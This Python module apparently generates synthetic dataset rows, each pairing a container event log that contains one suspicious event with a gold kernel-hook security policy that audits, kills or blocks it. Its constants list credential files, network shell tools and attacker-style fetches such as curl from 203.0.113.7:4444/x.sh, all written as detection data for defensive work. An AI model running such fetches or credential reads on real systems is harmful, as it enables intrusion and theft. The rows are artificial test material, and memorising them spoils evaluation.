"""Event log -> policy rows (input form B).

Input: {"events": [...], "goal": "audit" | "kill" | "block"}. Exactly one event carries
"suspicious": true. The gold policy targets that event's object (file path, executed binary,
destination address and port, or calling binary for syscalls), scoped to its pod labels.
goal audit -> Post; kill -> Sigkill; block -> Override where the hook allows it, else Sigkill.
"""
from __future__ import annotations

import json
import random
from typing import Any

from ..ir import IR, default_name, ir_id, validate_ir
from . import pools as P
from .gen_ir import is_heldout, lint_clean

KEY_FILES_READ = ["/etc/shadow", "/var/run/secrets/kubernetes.io/serviceaccount/token", "/root/.ssh/id_rsa", "/proc/1/environ",
                  "/etc/sudoers", "/opt/app/.env", "/etc/kubernetes/pki/ca.key", "/root/.ssh/authorized_keys", "/etc/passwd"]
KEY_FILES_WRITE = ["/etc/crontab", "/etc/ld.so.preload", "/root/.ssh/authorized_keys", "/etc/passwd", "/etc/hosts",
                   "/etc/sudoers", "/usr/local/bin/app", "/etc/resolv.conf"]
KEY_EXEC = ["curl", "wget", "nc", "ncat", "python3", "perl", "busybox", "nsenter", "kubectl", "apt-get", "gcc", "scp"]
KEY_ADDRS = ["203.0.113.7", "192.0.2.15", "192.0.2.80", "169.254.169.254", "10.0.12.34", "203.0.113.200"]
KEY_PORTS = [4444, 1337, 6379, 2375, 22, 3389, 9200, 8080, 6443]
SYSCALL_NAMES = {"sys_mount": "mount", "sys_ptrace": "ptrace", "sys_setuid": "setuid", "sys_pivot_root": "pivot_root"}

CONTEXT = [
    {"t": "exec", "binary": "/bin/sh", "args": ["-c", "id"], "parent": "/usr/local/bin/app"},
    {"t": "exec", "binary": "/usr/bin/id", "args": [], "parent": "/bin/sh"},
    {"t": "file_read", "binary": "/usr/local/bin/app", "path": "/app/config.yaml"},
    {"t": "connect", "binary": "/usr/local/bin/app", "daddr": "10.96.0.10", "dport": 53},
    {"t": "exec", "binary": "/usr/bin/uname", "args": ["-a"], "parent": "/bin/sh"},
    {"t": "file_read", "binary": "/bin/cat", "path": "/etc/os-release"},
    {"t": "connect", "binary": "/usr/local/bin/app", "daddr": "10.0.5.20", "dport": 5432},
    {"t": "exec", "binary": "/bin/ls", "args": ["-la", "/"], "parent": "/bin/sh"},
]


def _key_event(rng: random.Random, kind: str) -> tuple[dict[str, Any], dict[str, Any]]:
    """Return (event, partial IR)."""
    if kind == "file_read":
        path = rng.choice(KEY_FILES_READ)
        ev = {"t": "file_read", "binary": rng.choice(["/bin/cat", "/usr/bin/python3", "/usr/bin/base64", "/bin/tar"]), "path": path}
        return ev, {"hook": "security_file_permission", "match": [{"index": 0, "operator": "Equal", "values": [path]}, {"index": 1, "operator": "Equal", "values": ["4"]}]}
    if kind == "file_write":
        path = rng.choice(KEY_FILES_WRITE)
        ev = {"t": "file_write", "binary": rng.choice(["/bin/sh", "/usr/bin/tee", "/usr/bin/python3", "/bin/echo"]), "path": path}
        return ev, {"hook": "security_file_permission", "match": [{"index": 0, "operator": "Equal", "values": [path]}, {"index": 1, "operator": "Equal", "values": ["2"]}]}
    if kind == "exec":
        b = P.BINARIES[rng.choice(KEY_EXEC)]
        args = {"/usr/bin/curl": ["-s", "http://203.0.113.7:4444/x.sh"], "/usr/bin/wget": ["-qO-", "http://192.0.2.15/p"]}.get(b, ["-h"])
        ev = {"t": "exec", "binary": b, "args": args, "parent": rng.choice(["/bin/sh", "/bin/bash", "/usr/local/bin/app"])}
        return ev, {"hook": "security_bprm_check", "match": [{"index": 0, "operator": "Equal", "values": [b]}]}
    if kind == "connect":
        a, p = rng.choice(KEY_ADDRS), rng.choice(KEY_PORTS)
        ev = {"t": "connect", "binary": rng.choice(["/usr/bin/nc", "/usr/bin/curl", "/usr/bin/python3", "/bin/sh"]), "daddr": a, "dport": p}
        return ev, {"hook": "tcp_connect", "match": [{"index": 0, "operator": "DAddr", "values": [a]}, {"index": 0, "operator": "DPort", "values": [str(p)]}]}
    hook = rng.choice(list(SYSCALL_NAMES))
    b = P.BINARIES[rng.choice(P.SYSCALL_SUSPECTS[hook])]
    ev = {"t": "syscall", "binary": b, "syscall": SYSCALL_NAMES[hook]}
    return ev, {"hook": hook, "match": [], "binaries": {"operator": "In", "values": [b]}}


def sample_event_row(rng: random.Random) -> tuple[str, IR] | None:
    from ..catalog import HOOKS

    kind = rng.choices(["file_read", "file_write", "exec", "connect", "syscall"], weights=[25, 20, 22, 23, 10])[0]
    key, part = _key_event(rng, kind)
    app = rng.choice(P.LABEL_VALUES["app"])
    ns = rng.choice(P.NAMESPACES)
    goal = rng.choices(["audit", "kill", "block", None], weights=[35, 25, 25, 15])[0]
    hook = HOOKS[part["hook"]]
    if goal in (None, "audit"):
        mode, action = "audit", None
    elif goal == "kill" or not hook.override_capable:
        mode, action = "enforce", "Sigkill"
    else:
        mode, action = "enforce", "Override"
    ir: IR = {
        "family": hook.family, "hook": hook.call, "mode": mode, "enforce_action": action, "namespace": None,
        "pod_labels": {"app": app}, "binaries": part.get("binaries"), "match": part["match"], "name": "",
    }
    ir["name"] = default_name(ir)
    if validate_ir(ir) or not lint_clean(ir) or is_heldout(ir):
        return None
    ctx = [dict(e) for e in rng.sample(CONTEXT, rng.randint(1, 3))]
    key = dict(key, suspicious=True)
    pos = rng.randint(0, len(ctx))
    evs = ctx[:pos] + [key] + ctx[pos:]
    for e in evs:
        e["pod_labels"] = {"app": app}
        e["namespace"] = ns
    payload: dict[str, Any] = {"events": evs}
    if goal is not None:
        payload["goal"] = goal
    ir["ir_id"] = ir_id(ir)
    return json.dumps(payload, separators=(", ", ": ")), ir


def sample_event_rows(n: int, seed: int, exclude_ids: set[str]) -> list[tuple[str, IR]]:
    rng = random.Random(seed)
    out, seen_prompts = [], set()
    tries = 0
    while len(out) < n:
        tries += 1
        if tries > n * 100:
            break
        r = sample_event_row(rng)
        if r is None or r[1]["ir_id"] in exclude_ids or r[0] in seen_prompts:
            continue
        seen_prompts.add(r[0])
        out.append(r)
    return out
